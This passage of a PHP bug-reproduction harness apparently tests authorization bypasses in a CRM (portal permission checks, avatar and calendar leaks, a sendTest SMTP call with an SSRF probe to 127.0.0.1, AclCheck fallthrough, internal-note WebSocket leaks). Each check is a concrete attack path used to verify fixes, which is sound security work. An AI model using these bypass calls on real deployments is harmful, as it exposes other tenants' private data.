        $lowUser->set('workingTimeCalendarId', $wtCalendar->getId());
        $em->saveEntity($lowUser);
        $setupApp->getInjectableFactory()->create(AclCacheClearer::class)->clearForUser($lowUser);

        // Internal user with User read=all BUT User.avatar field read=no (specifically exercises
        // EntryPoints\Avatar::run()'s checkField(User::ENTITY_TYPE, 'avatar') independently of record read ACL).
        $fieldDeniedUser = reproCreateRegularUserWithRole(
            $setupApp,
            'repro_bug40_avatar_field_no',
            $password,
            [
                User::ENTITY_TYPE => [
                    Table::ACTION_READ => Table::LEVEL_ALL,
                ],
            ],
            [
                'fieldData' => (object) [
                    User::ENTITY_TYPE => (object) [
                        'avatar' => (object) [
                            Table::ACTION_READ => Table::LEVEL_NO,
                            Table::ACTION_EDIT => Table::LEVEL_NO,
                        ],
                    ],
                ],
            ],
        );
        $setupApp->getInjectableFactory()->create(AclCacheClearer::class)->clearForUser($fieldDeniedUser);

        // Portal tenant with Case read/stream=account and Email read=account.
        $accountA = $em->createEntity(Account::ENTITY_TYPE, ['name' => 'BUG40 Portal Account']);
        $contactA = $em->createEntity(Contact::ENTITY_TYPE, [
            'firstName' => 'Bug40',
            'lastName' => 'PortalContact',
            'accountId' => $accountA->getId(),
        ]);
        $portalRole = $em->createEntity(PortalRole::ENTITY_TYPE, [
            'name' => 'repro_bug40_portal_role',
            'data' => (object) [
                CaseObj::ENTITY_TYPE => (object) [
                    Table::ACTION_READ => PortalTable::LEVEL_ACCOUNT,
                    Table::ACTION_STREAM => PortalTable::LEVEL_ACCOUNT,
                ],
                Email::ENTITY_TYPE => (object) [
                    Table::ACTION_READ => PortalTable::LEVEL_ACCOUNT,
                ],
            ],
        ]);
        $portal = $em->createEntity(Portal::ENTITY_TYPE, [
            'name' => 'BUG40 Portal',
            'isActive' => true,
            'customId' => 'bug40portal',
            'portalRolesIds' => [$portalRole->getId()],
        ]);
        /** @var User $portalUser */
        $portalUser = $em->createEntity(User::ENTITY_TYPE, [
            User::FIELD_USER_NAME => 'repro_bug40_portal_user',
            'firstName' => 'Bug40',
            'lastName' => 'PortalUser',
            User::FIELD_PASSWORD => $passwordHash->hash($password),
            User::FIELD_TYPE => User::TYPE_PORTAL,
            User::FIELD_IS_ACTIVE => true,
            'contactId' => $contactA->getId(),
            'accountsIds' => [$accountA->getId()],
            'portalsIds' => [$portal->getId()],
            'portalRolesIds' => [$portalRole->getId()],
        ]);

        $ownPublicCase = $em->createEntity(CaseObj::ENTITY_TYPE, [
            'name' => 'BUG40 Public Case',
            'accountId' => $accountA->getId(),
            'isInternal' => false,
        ]);
        $ownInternalCase = $em->createEntity(CaseObj::ENTITY_TYPE, [
            'name' => 'BUG40 Internal Case',
            'accountId' => $accountA->getId(),
            'isInternal' => true,
        ]);

        $smtpCapture = reproCreateSmtpCapture($applicationParams);
        $adminApp = reproBootAuthenticatedApp($smtpCapture['params'], $adminUser, $adminPassword);
        $lowApp = reproBootAuthenticatedApp($smtpCapture['params'], 'repro_bug40_low', $password);
        $fieldDeniedApp = reproBootAuthenticatedApp($applicationParams, 'repro_bug40_avatar_field_no', $password);
        $portalApp = reproBootAuthenticatedPortalApp(
            $smtpCapture['params'],
            $portal->getId(),
            'repro_bug40_portal_user',
            $password,
        );

        // --- Sub-check A: Portal\AclManager::checkUserPermission() ---
        /** @var AclManager $portalAclManager */
        $portalAclManager = $portalApp->getContainer()->getByClass(AclManager::class);
        /** @var EntityManager $portalEm */
        $portalEm = $portalApp->getContainer()->getByClass(EntityManager::class);
        /** @var User $portalUserInPortal */
        $portalUserInPortal = $portalEm->getRDBRepositoryByClass(User::class)->getById($portalUser->getId());
        /** @var User $targetUserInPortal */
        $targetUserInPortal = $portalEm->getRDBRepositoryByClass(User::class)->getById($targetUser->getId());

        $subACtrlSelfPermOk = $portalAclManager->checkUserPermission(
            $portalUserInPortal,
            $portalUserInPortal,
            Permission::USER,
        );
        $subALeakUserPerm = $portalAclManager->checkUserPermission(
            $portalUserInPortal,
            $targetUserInPortal,
            Permission::USER,
        );
        $subALeakAssignPerm = $portalAclManager->checkUserPermission(
            $portalUserInPortal,
            $targetUserInPortal,
            Permission::ASSIGNMENT,
        );

        // --- Sub-check B (SP-01): EntryPoints\Avatar ---
        $invokeAvatar = static function (Application $app, string $uid): array {
            $psrReq = (new ServerRequestFactory())
                ->createServerRequest('GET', '/')
                ->withQueryParams([
                    'entryPoint' => 'avatar',
                    'id' => $uid,
                    'size' => 'small',
                ]);
            $req = new RequestWrapper($psrReq);
            $resp = new ResponseWrapper(new Response());
            /** @var Avatar $ep */
            $ep = $app->getInjectableFactory()->create(Avatar::class);
            try {
                $ep->run($req, $resp);
            } catch (Forbidden) {
                return [
                    'forbidden' => true,
                    'status' => 403,
                    'etag' => '',
                    'bodyLen' => 0,
                ];
            }

            $bodyStream = $resp->getBody();
            $bodyStream->rewind();
            $body = $bodyStream->getContents();

            return [
                'forbidden' => false,
                'status' => $resp->getStatusCode(),
                'etag' => (string) ($resp->getHeader('Etag') ?? ''),
                'bodyLen' => strlen($body),
            ];
        };

        /** @var Acl $fieldDeniedAcl */
        $fieldDeniedAcl = $fieldDeniedApp->getContainer()->getByClass(Acl::class);
        $subBFieldAclSanityOk = $fieldDeniedAcl->checkEntityRead($targetUser)
            && !$fieldDeniedAcl->checkField(User::ENTITY_TYPE, 'avatar');

        $avatarAdminCtrl = $invokeAvatar($adminApp, $targetUser->getId());
        $avatarLowSelfCtrl = $invokeAvatar($lowApp, $lowUser->getId());
        $avatarPortalSelfCtrl = $invokeAvatar($portalApp, $portalUser->getId());
        $avatarPortalAttack = $invokeAvatar($portalApp, $targetUser->getId());
        $avatarLowAttack = $invokeAvatar($lowApp, $targetUser->getId());
        $avatarFieldDeniedAttack = $invokeAvatar($fieldDeniedApp, $targetUser->getId());

        $subBCtrlOk = $subBFieldAclSanityOk
            && !$avatarAdminCtrl['forbidden']
            && $avatarAdminCtrl['status'] === 200
            && $avatarAdminCtrl['etag'] === $avatarAtt->getId()
            && $avatarAdminCtrl['bodyLen'] > 0
            && !$avatarLowSelfCtrl['forbidden']
            && $avatarLowSelfCtrl['status'] === 200
            && $avatarLowSelfCtrl['etag'] !== ''
            && $avatarLowSelfCtrl['etag'] !== 'blank'
            && $avatarLowSelfCtrl['bodyLen'] > 0
            && !$avatarPortalSelfCtrl['forbidden']
            && $avatarPortalSelfCtrl['status'] === 200
            && $avatarPortalSelfCtrl['etag'] !== ''
            && $avatarPortalSelfCtrl['etag'] !== 'blank'
            && $avatarPortalSelfCtrl['bodyLen'] > 0;
        $subBPortalLeaked = !$avatarPortalAttack['forbidden']
            && $avatarPortalAttack['status'] !== 403
            && $avatarPortalAttack['etag'] !== 'blank';
        $subBLowLeaked = !$avatarLowAttack['forbidden']
            && $avatarLowAttack['status'] !== 403
            && $avatarLowAttack['etag'] !== 'blank';
        $subBFieldAclLeaked = !$avatarFieldDeniedAttack['forbidden']
            && $avatarFieldDeniedAttack['status'] !== 403
            && $avatarFieldDeniedAttack['etag'] !== 'blank';

        // --- Sub-check C (SP-02): Calendar GetBusyRanges & fetchBusyRangesForUsers (>20-day span) ---
        $busyFrom = '2026-01-01 00:00:00';
        $busyTo = '2026-02-15 00:00:00';

        $subCPortalBlocked = false;
        $subCPortalLeaked = false;
        try {
            $busyReq = new RequestWrapper(
                (new ServerRequestFactory())
                    ->createServerRequest('GET', '/api/v1/Activities/action/busyRanges')
                    ->withQueryParams([
                        'from' => $busyFrom,
                        'to' => $busyTo,
                        'userIdList' => $targetUser->getId(),
                    ])
            );
            /** @var GetBusyRanges $busyAction */
            $busyAction = $portalApp->getInjectableFactory()->create(GetBusyRanges::class);
            $busyResp = $busyAction->process($busyReq);
            $busyStream = $busyResp->getBody();
            $busyStream->rewind();
            $busyDecoded = json_decode($busyStream->getContents(), true);
            $subCPortalLeaked = is_array($busyDecoded)
                && isset($busyDecoded[$targetUser->getId()])
                && is_array($busyDecoded[$targetUser->getId()])
                && count($busyDecoded[$targetUser->getId()]) > 0;
        } catch (Forbidden) {
            $subCPortalBlocked = true;
        }

        /** @var Acl $lowAcl */
        $lowAcl = $lowApp->getContainer()->getByClass(Acl::class);
        $subCLowCalPermSanityOk = !$lowAcl->checkUserPermission($targetUser, Permission::USER_CALENDAR);

        /** @var CalendarService $lowCalSvc */
        $lowCalSvc = $lowApp->getInjectableFactory()->create(CalendarService::class);

        // Standalone positive control: self-only query inside a valid <=20-day window (9 days)
        // so strict-Forbidden fixes and empty-over-max-range fixes never break the control.
        $busyCtrlTo = '2026-01-10 00:00:00';
        $subCLowSelfCtrlOk = false;
        if ($subCLowCalPermSanityOk) {
            $lowSelfBusyMap = $lowCalSvc->fetchBusyRangesForUsers(
                [$lowUser->getId()],
                DateTime::fromString($busyFrom),
                DateTime::fromString($busyCtrlTo),
            );
            $subCLowSelfCtrlOk = isset($lowSelfBusyMap[$lowUser->getId()])
                && count($lowSelfBusyMap[$lowUser->getId()]) > 0;
        }

        // Attack calls over >20-day span (45 days): BOTH single-target and mixed-target calls
        // wrapped in try/catch (Forbidden) so silent-skip, strict-Forbidden, and empty-over-max-range
        // fixes all cleanly evaluate to FIXED.
        $subCLowSingleBlocked = false;
        $subCLowSingleLeaked = false;
        try {
            $lowBusySingleMap = $lowCalSvc->fetchBusyRangesForUsers(
                [$targetUser->getId()],
                DateTime::fromString($busyFrom),
                DateTime::fromString($busyTo),
            );
            $subCLowSingleLeaked = isset($lowBusySingleMap[$targetUser->getId()])
                && count($lowBusySingleMap[$targetUser->getId()]) > 0;
        } catch (Forbidden) {
            $subCLowSingleBlocked = true;
        }

        $subCLowMixedBlocked = false;
        $subCLowMixedLeaked = false;
        try {
            $lowBusyMixedMap = $lowCalSvc->fetchBusyRangesForUsers(
                [$targetUser->getId(), $lowUser->getId()],
                DateTime::fromString($busyFrom),
                DateTime::fromString($busyTo),
            );
            $subCLowMixedLeaked = isset($lowBusyMixedMap[$targetUser->getId()])
                && count($lowBusyMixedMap[$targetUser->getId()]) > 0;
        } catch (Forbidden) {
            $subCLowMixedBlocked = true;
        }

        $subCLowLeaked = $subCLowSingleLeaked || $subCLowMixedLeaked;

        // --- Sub-check D (SP-04): PostSendTest & SendService::sendTestEmail ---
        $invokeSendTest = static function (Application $app, array $payload): array {
            $psrReq = (new ServerRequestFactory())
                ->createServerRequest('POST', '/api/v1/Email/action/sendTest')
                ->withHeader('Content-Type', 'application/json');
            $psrReq->getBody()->write(json_encode($payload, JSON_THROW_ON_ERROR));
            $psrReq->getBody()->rewind();
            $req = new RequestWrapper($psrReq);
            /** @var PostSendTest $action */
            $action = $app->getInjectableFactory()->create(PostSendTest::class);
            try {
                $action->process($req);

                return ['ok' => true, 'forbidden' => false, 'message' => ''];
            } catch (Forbidden $e) {
                return ['ok' => false, 'forbidden' => true, 'message' => $e->getMessage()];
            }
        };

        $extIpPayload = static fn (string $destEmail): array => [
            'server' => '93.184.216.34',
            'port' => 587,
            'auth' => true,
            'username' => 'bug40-victim',
            'password' => '',
            'type' => 'emailAccount',
            'id' => $victimEmailAccountId,
            'fromAddress' => 'bug40-victim@example.com',
            'emailAddress' => $destEmail,
        ];

        $delivBeforeCtrl = count(($smtpCapture['getDeliveries'])());
        $sendTestAdminRes = $invokeSendTest($adminApp, $extIpPayload('bug40-admin-ctrl@example.com'));
        $delivAfterCtrl = count(($smtpCapture['getDeliveries'])());
        $subDAdminCtrlOk = $sendTestAdminRes['ok'] && ($delivAfterCtrl - $delivBeforeCtrl) === 1;

        $delivBeforePortal = count(($smtpCapture['getDeliveries'])());
        $sendTestPortalRes = $invokeSendTest($portalApp, $extIpPayload('bug40-portal-attack@example.com'));
        $delivAfterPortal = count(($smtpCapture['getDeliveries'])());
        $subDPortalLeaked = !$sendTestPortalRes['forbidden'] || ($delivAfterPortal - $delivBeforePortal) > 0;

        $delivBeforeLow = count(($smtpCapture['getDeliveries'])());
        $sendTestLowRes = $invokeSendTest($lowApp, $extIpPayload('bug40-low-attack@example.com'));
        $delivAfterLow = count(($smtpCapture['getDeliveries'])());
        $subDLowLeaked = !$sendTestLowRes['forbidden'] || ($delivAfterLow - $delivBeforeLow) > 0;

        $internalIpPayload = $extIpPayload('bug40-ssrf-probe@example.com');
        $internalIpPayload['server'] = '127.0.0.1';
        $sendTestHostOrderRes = $invokeSendTest($lowApp, $internalIpPayload);
        // On unfixed HEAD, HostCheck runs before authorization and throws "Not allowed internal host.".
        $subDHitHostCheckBeforeAuth = !$sendTestHostOrderRes['forbidden']
            || $sendTestHostOrderRes['message'] === 'Not allowed internal host.';

        // --- Sub-check E (SP-03): Console\Commands\AclCheck & Hooks\Note\WebSocketSubmit ---
        $runAclCheck = static function (string $userId, string $scope, string $id, string $action) use ($setupApp): array {
            $io = new class () extends ConsoleIO {
                public string $captured = '';

                public function write(string $string): void
                {
                    $this->captured .= $string;
                }

                public function writeLine(string $string): void
                {
                    $this->captured .= $string . PHP_EOL;
                }

                public function writeError(string $string): void
                {
                }

                public function writeErrorLine(string $string): void
                {
                }
            };

            // Snapshot PHP error/exception handlers because unfixed AclCheck::processPortal() instantiates
            // PortalApplication without noErrorHandler: true and pushes handlers onto the stack.
            $sentinelErr = static fn (): bool => false;
            $prevErrHandler = set_error_handler($sentinelErr);
            restore_error_handler();
            $sentinelExc = static function (Throwable $e): void {
            };
            $prevExcHandler = set_exception_handler($sentinelExc);
            restore_exception_handler();

            try {
                /** @var AclCheck $cmd */
                $cmd = $setupApp->getInjectableFactory()->create(AclCheck::class);
                $cmd->run(
                    new ConsoleCommandParams(
                        [
                            'userId' => $userId,
                            'scope' => $scope,
                            'id' => $id,
                            'action' => $action,
                        ],
                        [],
                        [],
                    ),
                    $io,
                );
            } finally {
                // Pop any extra error/exception handlers pushed by PortalApplication during AclCheck.
                for ($guard = 0; $guard < 10; $guard++) {
                    $curErr = set_error_handler($sentinelErr);
                    restore_error_handler();
                    if ($curErr === $prevErrHandler) {
                        break;
                    }
                    restore_error_handler();
                }
                for ($guard = 0; $guard < 10; $guard++) {
                    $curExc = set_exception_handler($sentinelExc);
                    restore_exception_handler();
                    if ($curExc === $prevExcHandler) {
                        break;
                    }
                    restore_exception_handler();
                }
            }

            return [
                'exitStatus' => $io->getExitStatus(),
                'output' => trim($io->captured),
            ];
        };

        $aclCheckCtrl = $runAclCheck(
            $portalUser->getId(),
            CaseObj::ENTITY_TYPE,
            $ownPublicCase->getId(),
            Table::ACTION_STREAM,
        );
        $aclCheckAttack = $runAclCheck(
            $portalUser->getId(),
            CaseObj::ENTITY_TYPE,
            $ownInternalCase->getId(),
            Table::ACTION_STREAM,
        );
        // On unfixed HEAD, missing `return;` after processPortal() prints 'true' twice ('truetrue') for an
        // allowed public Case; on fixed code it returns immediately and prints 'true' once.
        // Flag $aclCheckCtrl['output'] !== 'true' as bypassed so a partial fix that still omits `return;`
        // cannot falsely report FIXED.
        $subEAclCheckCtrlOk = $aclCheckCtrl['exitStatus'] === 0
            && in_array($aclCheckCtrl['output'], ['true', 'truetrue'], true);
        $subEAclCheckBypassed = $aclCheckAttack['exitStatus'] === 0
            || str_contains($aclCheckAttack['output'], 'true')
            || $aclCheckCtrl['output'] !== 'true';

        // Note\WebSocketSubmit::afterSave() end-to-end via real ORM HookManager + recording WebSocketSender.
        // Defer enabling useWebSocket until right before $wsApp so setup saves never hit ZeroMQSender.
        $restoreWsConfig = reproSetTempConfig($setupApp, ['useWebSocket' => true]);
        $wsSender = new class () implements WebSocketSender {
            /** @var list<string> */
            private array $messages = [];

            public function send(string $message): void
            {
                $this->messages[] = $message;
            }

            public function reset(): void
            {
                $this->messages = [];
            }

            /**
             * @return list<string>
             */
            public function getMessages(): array
            {
                return $this->messages;
            }
        };
        $wsParams = new ApplicationParams(
            noErrorHandler: $applicationParams->noErrorHandler,
            binding: new class ($wsSender) implements BindingProcessor {
                public function __construct(private WebSocketSender $sender)
                {
                }

                public function process(Binder $binder): void
                {
                    $binder->bindInstance(WebSocketSender::class, $this->sender);
                }
            },
        );
        $wsApp = new Application($wsParams);
        $wsApp->setupSystemUser();
        /** @var EntityManager $wsEm */
        $wsEm = $wsApp->getContainer()->getByClass(EntityManager::class);

        $wsSender->reset();
        $wsEm->createEntity(Note::ENTITY_TYPE, [
            'type' => Note::TYPE_POST,
            'parentType' => CaseObj::ENTITY_TYPE,
            'parentId' => $ownPublicCase->getId(),
            'post' => 'BUG40 Public Stream Post',
            'isInternal' => false,
        ]);
        $expectedTopic = 'streamUpdate.Case.' . $ownPublicCase->getId();
        $subEWsPublicCtrlOk = false;
        foreach ($wsSender->getMessages() as $msg) {
            if (str_contains($msg, $expectedTopic)) {
                $subEWsPublicCtrlOk = true;
                break;
            }
        }

        $wsSender->reset();
        /** @var Note $internalNote */
        $internalNote = $wsEm->createEntity(Note::ENTITY_TYPE, [
            'type' => Note::TYPE_POST,
            'parentType' => CaseObj::ENTITY_TYPE,
            'parentId' => $ownPublicCase->getId(),
            'post' => 'BUG40 Internal Stream Secret',
            'isInternal' => true,
        ]);
        // Also save an update on the internal Note to cover the `!$entity->isNew()` recordUpdate/streamUpdate path.
        $internalNote->set('post', 'BUG40 Internal Stream Secret Updated');
        $wsEm->saveEntity($internalNote);
        $subEWsInternalLeaked = false;
        foreach ($wsSender->getMessages() as $msg) {
            if (
                str_contains($msg, $expectedTopic)
                || str_contains($msg, 'recordUpdate.Note.' . $internalNote->getId())
            ) {
                $subEWsInternalLeaked = true;
                break;
            }
        }
    } finally {
        reproRunCleanupSteps(
            static function () use ($restoreWsConfig): void {
                if ($restoreWsConfig !== null) {
                    $restoreWsConfig();
                }
            },
            $restoreConfig,
            static function () use ($em, $victimEmailAccountId): void {
                if ($victimEmailAccountId !== null) {
                    $loadedEa = $em->getEntityById(EmailAccount::ENTITY_TYPE, $victimEmailAccountId);
                    if ($loadedEa !== null) {
                        $em->removeEntity($loadedEa);
                    }
                }
            },
        );
    }

    $controlsOk = $subACtrlSelfPermOk
        && $subBCtrlOk
        && $subCLowSelfCtrlOk
        && $subDAdminCtrlOk
        && $subEAclCheckCtrlOk
        && $subEWsPublicCtrlOk;

    $anyBypass = $subALeakUserPerm
        || $subALeakAssignPerm
        || $subBPortalLeaked
        || $subBLowLeaked
        || $subBFieldAclLeaked
        || $subCPortalLeaked
        || !$subCPortalBlocked
        || $subCLowLeaked
        || $subDPortalLeaked
        || $subDLowLeaked
        || $subDHitHostCheckBeforeAuth
        || $subEAclCheckBypassed
        || $subEWsInternalLeaked;

    if (!$controlsOk) {
        $status = 'ERROR';
    } elseif ($anyBypass) {
        $status = 'REPRODUCED';
    } else {
        $status = 'FIXED';
    }

    return [
        'bugId' => BUG_40_ID,
        'status' => $status,
        'expected' => 'All Batch SP-A positive controls pass (Portal self userPerm, Admin/self Avatar, lowUser own '
            . 'busy ranges, Admin PostSendTest, Portal public Case AclCheck, public Note WS submit) while all 5 '
            . 'attack vectors are blocked (Portal checkUserPermission, Avatar User-read & avatar-field ACL, '
            . 'GetBusyRanges/fetchBusyRangesForUsers, PostSendTest auth+ordering, AclCheck fallthrough & internal Note WS broadcast).',
        'actual' => sprintf(
            'ctrls(A=%s,B=%s,C=%s,D=%s,E_acl=%s,E_ws=%s); '
            . 'A[userPerm=%s,assignPerm=%s]; B[portalAvatarLeak=%s,lowAvatarLeak=%s,fieldAclAvatarLeak=%s]; '
            . 'C[portalBlocked=%s,portalLeak=%s,lowLeak=%s(single=%s/blk=%s,mixed=%s/blk=%s)]; '
            . 'D[portalLeak=%s,lowLeak=%s,hostBeforeAuth=%s]; '
            . 'E[aclCheckBypass=%s(exit=%d,out=%s),wsInternalLeak=%s].',
            $subACtrlSelfPermOk ? 'YES' : 'NO',
            $subBCtrlOk ? 'YES' : 'NO',
            $subCLowSelfCtrlOk ? 'YES' : 'NO',
            $subDAdminCtrlOk ? 'YES' : 'NO',
            $subEAclCheckCtrlOk ? 'YES' : 'NO',
            $subEWsPublicCtrlOk ? 'YES' : 'NO',
            $subALeakUserPerm ? 'YES' : 'NO',
            $subALeakAssignPerm ? 'YES' : 'NO',
            $subBPortalLeaked ? 'YES' : 'NO',
            $subBLowLeaked ? 'YES' : 'NO',
            $subBFieldAclLeaked ? 'YES' : 'NO',
            $subCPortalBlocked ? 'YES' : 'NO',
            $subCPortalLeaked ? 'YES' : 'NO',
            $subCLowLeaked ? 'YES' : 'NO',
            $subCLowSingleLeaked ? 'YES' : 'NO',
            $subCLowSingleBlocked ? 'YES' : 'NO',
            $subCLowMixedLeaked ? 'YES' : 'NO',
            $subCLowMixedBlocked ? 'YES' : 'NO',
            $subDPortalLeaked ? 'YES' : 'NO',
            $subDLowLeaked ? 'YES' : 'NO',
            $subDHitHostCheckBeforeAuth ? 'YES' : 'NO',
            $subEAclCheckBypassed ? 'YES' : 'NO',
            $aclCheckAttack['exitStatus'],
            $aclCheckAttack['output'],
            $subEWsInternalLeaked ? 'YES' : 'NO',
        ),
        'evidence' => [
            'subACtrlSelfPermOk' => $subACtrlSelfPermOk,
            'subALeakUserPerm' => $subALeakUserPerm,
            'subALeakAssignPerm' => $subALeakAssignPerm,
            'subBCtrlOk' => $subBCtrlOk,
            'subBFieldAclSanityOk' => $subBFieldAclSanityOk,
            'avatarPortalAttackEtag' => $avatarPortalAttack['etag'],
            'avatarLowAttackEtag' => $avatarLowAttack['etag'],
            'avatarFieldDeniedAttackEtag' => $avatarFieldDeniedAttack['etag'],
            'subBPortalLeaked' => $subBPortalLeaked,
            'subBLowLeaked' => $subBLowLeaked,
            'subBFieldAclLeaked' => $subBFieldAclLeaked,
            'subCLowSelfCtrlOk' => $subCLowSelfCtrlOk,
            'subCPortalBlocked' => $subCPortalBlocked,
            'subCPortalLeaked' => $subCPortalLeaked,
            'subCLowSingleBlocked' => $subCLowSingleBlocked,
            'subCLowSingleLeaked' => $subCLowSingleLeaked,
            'subCLowMixedBlocked' => $subCLowMixedBlocked,
            'subCLowMixedLeaked' => $subCLowMixedLeaked,
            'subCLowLeaked' => $subCLowLeaked,
            'subDAdminCtrlOk' => $subDAdminCtrlOk,
            'subDPortalLeaked' => $subDPortalLeaked,
            'subDLowLeaked' => $subDLowLeaked,
            'subDHitHostCheckBeforeAuth' => $subDHitHostCheckBeforeAuth,
            'sendTestHostOrderMessage' => $sendTestHostOrderRes['message'],
            'subEAclCheckCtrlOk' => $subEAclCheckCtrlOk,
            'subEAclCheckBypassed' => $subEAclCheckBypassed,
            'aclCheckAttack' => $aclCheckAttack,
            'subEWsPublicCtrlOk' => $subEWsPublicCtrlOk,
            'subEWsInternalLeaked' => $subEWsInternalLeaked,
        ],
        'sourceFile' => $sourceFile,
    ];
}

/**
 * BUG-41 (Batch SP-B P0 — SP-05 + SP-07):
 *   A. `Tools\Notification\RecordService::get()` re-hydrates live Note entities into Portal users'
 *      Notification list without re-checking Note `isInternal` or parent Case ACL, leaking both
 *      Notes flipped to `isInternal=true` AND Notes on Cases reassigned to another tenant Account.
 *   B. `Classes\AclPortal\Attachment\AccessChecker::checkEntityRead()` falls through to
 *      `$this->defaultAccessChecker->checkEntityRead()` (`own`), allowing a Portal user who uploaded
 *      an Attachment to keep downloading it via `EntryPoints\Download` after the parent Case (or the
 *      parent non-internal Note's Case) is reassigned to another tenant Account.
 *
 * @return array<string, mixed>
 */
function runBug41PortalNotificationLiveNoteAndAttachmentAclBypass(
    Application $setupApp,
    ApplicationParams $applicationParams,
    string $adminUser,
    string $adminPassword,
): array {
    $sourceFile = BUG_SOURCE_FILES[BUG_41_ID];
    $password = 'Bug41Pass123!';

    /** @var EntityManager $em */
    $em = $setupApp->getContainer()->getByClass(EntityManager::class);
    /** @var Config $config */
    $config = $setupApp->getContainer()->getByClass(Config::class);
    $passwordHash = new PasswordHash($config);

    $accountA = $em->createEntity(Account::ENTITY_TYPE, ['name' => 'BUG41 Tenant Alpha']);
    $accountB = $em->createEntity(Account::ENTITY_TYPE, ['name' => 'BUG41 Tenant Beta']);
    $contactA = $em->createEntity(Contact::ENTITY_TYPE, [
        'firstName' => 'Bug41',
        'lastName' => 'PortalContactA',
        'accountId' => $accountA->getId(),
    ]);

    $portalRole = $em->createEntity(PortalRole::ENTITY_TYPE, [
        'name' => 'repro_bug41_portal_role',
        'data' => (object) [
            CaseObj::ENTITY_TYPE => (object) [
                Table::ACTION_READ => PortalTable::LEVEL_ACCOUNT,
                Table::ACTION_STREAM => PortalTable::LEVEL_ACCOUNT,
                Table::ACTION_CREATE => Table::LEVEL_NO,
                Table::ACTION_EDIT => Table::LEVEL_NO,
                Table::ACTION_DELETE => Table::LEVEL_NO,
            ],
        ],
    ]);
    $portal = $em->createEntity(Portal::ENTITY_TYPE, [
        'name' => 'BUG41 Portal',
        'isActive' => true,
        'customId' => 'bug41portal',
        'portalRolesIds' => [$portalRole->getId()],
    ]);

    /** @var User $portalUser */
    $portalUser = $em->createEntity(User::ENTITY_TYPE, [
        User::FIELD_USER_NAME => 'repro_bug41_portal_user',
        'firstName' => 'Bug41',
        'lastName' => 'PortalUserA',
        User::FIELD_PASSWORD => $passwordHash->hash($password),
        User::FIELD_TYPE => User::TYPE_PORTAL,
        User::FIELD_IS_ACTIVE => true,
        'contactId' => $contactA->getId(),
        'accountsIds' => [$accountA->getId()],
        'portalsIds' => [$portal->getId()],
        'portalRolesIds' => [$portalRole->getId()],
    ]);

    $caseStayA = $em->createEntity(CaseObj::ENTITY_TYPE, [
        'name' => 'BUG41 Case Stays Tenant Alpha',
        'accountId' => $accountA->getId(),
        'isInternal' => false,
    ]);
    $caseMoveToB = $em->createEntity(CaseObj::ENTITY_TYPE, [
        'name' => 'BUG41 Case Moves To Tenant Beta',
        'accountId' => $accountA->getId(),
        'isInternal' => false,
    ]);

    $seededNoteIds = [];

    try {
        /** @var StreamService $streamService */
        $streamService = $setupApp->getInjectableFactory()->create(StreamService::class);
        $streamService->followEntity($caseStayA, $portalUser->getId(), false);
        $streamService->followEntity($caseMoveToB, $portalUser->getId(), false);

        $adminApp = reproBootAuthenticatedApp($applicationParams, $adminUser, $adminPassword);
        /** @var User $adminSessionUser */
        $adminSessionUser = $adminApp->getContainer()->getByClass(User::class);
        /** @var ServiceContainer $adminServices */
        $adminServices = $adminApp->getContainer()->get('recordServiceContainer');
        $noteSvc = $adminServices->get(Note::ENTITY_TYPE);

        $ctrlPublicToken = 'BUG41_CONTROL_PUBLIC_NOTE';
        $flippedInternalToken = 'BUG41_FLIPPED_INTERNAL_SECRET';
        $movedTenantToken = 'BUG41_TENANT_B_SECRET_NOTE';

        $publicControlNote = $noteSvc->create((object) [
            'type' => Note::TYPE_POST,
            'parentType' => CaseObj::ENTITY_TYPE,
            'parentId' => $caseStayA->getId(),
            'post' => $ctrlPublicToken,
            'isInternal' => false,
        ], CreateParams::create())->getEntity();

        $flippedInternalNote = $noteSvc->create((object) [
            'type' => Note::TYPE_POST,
            'parentType' => CaseObj::ENTITY_TYPE,
            'parentId' => $caseStayA->getId(),
            'post' => 'BUG41_INITIALLY_PUBLIC_NOTE',
            'isInternal' => false,
        ], CreateParams::create())->getEntity();

        $movedTenantNote = $noteSvc->create((object) [
            'type' => Note::TYPE_POST,
            'parentType' => CaseObj::ENTITY_TYPE,
            'parentId' => $caseMoveToB->getId(),
            'post' => $movedTenantToken,
            'isInternal' => false,
        ], CreateParams::create())->getEntity();

        $seededNoteIds = [
            $publicControlNote->getId(),
            $flippedInternalNote->getId(),
            $movedTenantNote->getId(),
        ];

        $quotedNoteIds = implode("','", $seededNoteIds);
        $seededNotifCount = (int) $em->getSqlExecutor()
            ->execute(
                "SELECT COUNT(*) FROM notification WHERE user_id = '{$portalUser->getId()}'"
                . " AND related_id IN ('{$quotedNoteIds}') AND deleted = 0"
            )
            ->fetchColumn();
        $setupNotifsOk = $seededNotifCount === 3;

        // Seed 4 real file-backed Attachments BEFORE reassigning $caseMoveToB.
        $ctrlReadableBytes = 'BUG41_CONTROL_READABLE_BYTES';
        $adminMovedCaseBytes = 'BUG41_ADMIN_MOVED_CASE_BYTES';
        $portalMovedCaseBytes = 'BUG41_PORTAL_MOVED_CASE_SECRET';
        $portalMovedNoteBytes = 'BUG41_PORTAL_MOVED_NOTE_SECRET';

        /** @var Attachment $controlReadableAtt */
        $controlReadableAtt = $em->createEntity(
            Attachment::ENTITY_TYPE,
            [
                'name' => 'bug41-ctrl-readable.txt',
                'type' => 'text/plain',
                'role' => Attachment::ROLE_ATTACHMENT,
                'parentType' => CaseObj::ENTITY_TYPE,
                'parentId' => $caseStayA->getId(),
                'contents' => $ctrlReadableBytes,
            ],
            [SaveOption::CREATED_BY_ID => $adminSessionUser->getId()],
        );

        /** @var Attachment $controlAdminAttMovedCase */
        $controlAdminAttMovedCase = $em->createEntity(
            Attachment::ENTITY_TYPE,
            [
                'name' => 'bug41-admin-moved-case.txt',
                'type' => 'text/plain',
                'role' => Attachment::ROLE_ATTACHMENT,
                'parentType' => CaseObj::ENTITY_TYPE,
                'parentId' => $caseMoveToB->getId(),
                'contents' => $adminMovedCaseBytes,
            ],
            [SaveOption::CREATED_BY_ID => $adminSessionUser->getId()],
        );

        /** @var Attachment $portalAttMovedCase */
        $portalAttMovedCase = $em->createEntity(
            Attachment::ENTITY_TYPE,
            [
                'name' => 'bug41-portal-moved-case.txt',
                'type' => 'text/plain',
                'role' => Attachment::ROLE_ATTACHMENT,
                'parentType' => CaseObj::ENTITY_TYPE,
                'parentId' => $caseMoveToB->getId(),
                'contents' => $portalMovedCaseBytes,
            ],
            [SaveOption::CREATED_BY_ID => $portalUser->getId()],
        );

        /** @var Attachment $portalAttMovedNote */
        $portalAttMovedNote = $em->createEntity(
            Attachment::ENTITY_TYPE,
            [
                'name' => 'bug41-portal-moved-note.txt',
                'type' => 'text/plain',
